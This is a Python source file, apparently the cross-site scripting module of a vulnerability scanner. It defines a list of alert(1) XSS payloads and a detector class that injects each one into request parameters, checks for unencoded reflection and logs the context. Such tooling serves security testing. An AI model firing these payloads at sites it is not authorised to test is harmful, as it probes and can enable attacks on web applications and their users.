import re
from sqmapx.utils.logger import setup_logger

log = setup_logger()

PAYLOADS = [
    "<script>alert(1)</script>",
    "\"><script>alert(1)</script>",
    "';alert(1);//",
    "<img src=x onerror=alert(1)>",
    "\"><img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "javascript:alert(1)",
    "<body onload=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "'';!--\"<XSS>=&{()}",
    "<details open ontoggle=alert(1)>",
    "\" autofocus onfocus=alert(1) x=\"",
    "<input autofocus onfocus=alert(1)>",
    "<marquee onstart=alert(1)>",
    "<a href=\"javascript:alert(1)\">click</a>",
]

ENCODED_MARKERS = ["&lt;", "&gt;", "&quot;", "&#39;", "&#x27;"]

class XssDetector:
    def __init__(self, requester, cfg):
        self.req = requester
        self.cfg = cfg

    async def _send(self, method, url, param, payload, params):
        p = dict(params)
        p[param] = payload
        if method == "GET":
            return await self.req.request("GET", url, params=p)
        return await self.req.request(method, url, data=p)

    def _is_reflected(self, payload: str, text: str) -> bool:
        # Exact match → reflected without encoding
        if payload in text:
            return True
        return False

    def _is_encoded(self, payload: str, text: str) -> bool:
        # If the payload's angle brackets are encoded, it's safe
        core = payload.replace("<", "").replace(">", "")
        return any(m in text for m in ENCODED_MARKERS) and core in text

    def _context(self, payload: str, text: str) -> str:
        idx = text.find(payload)
        if idx == -1:
            return "unknown"
        snippet = text[max(0, idx - 40):idx + len(payload) + 40]
        if "<script" in snippet.lower():
            return "script"
        if '="' in snippet or "='" in snippet:
            return "attribute"
        return "html-body"

    async def scan(self, method, url, param, params) -> list:
        findings = []
        for payload in PAYLOADS:
            r = await self._send(method, url, param, payload, params)
            if not r:
                continue
            if self._is_reflected(payload, r["text"]):
                findings.append({
                    "param": param,
                    "type": "xss",
                    "payload": payload,
                    "context": self._context(payload, r["text"]),
                    "url": url,
                    "method": method,
                })
                log.success(f"[xss] param={param} payload={payload[:40]} context={self._context(payload, r['text'])}")
                break
            if self._is_encoded(payload, r["text"]):
                log.debug(f"[xss] encoded (safe) param={param} payload={payload[:30]}")
        return findings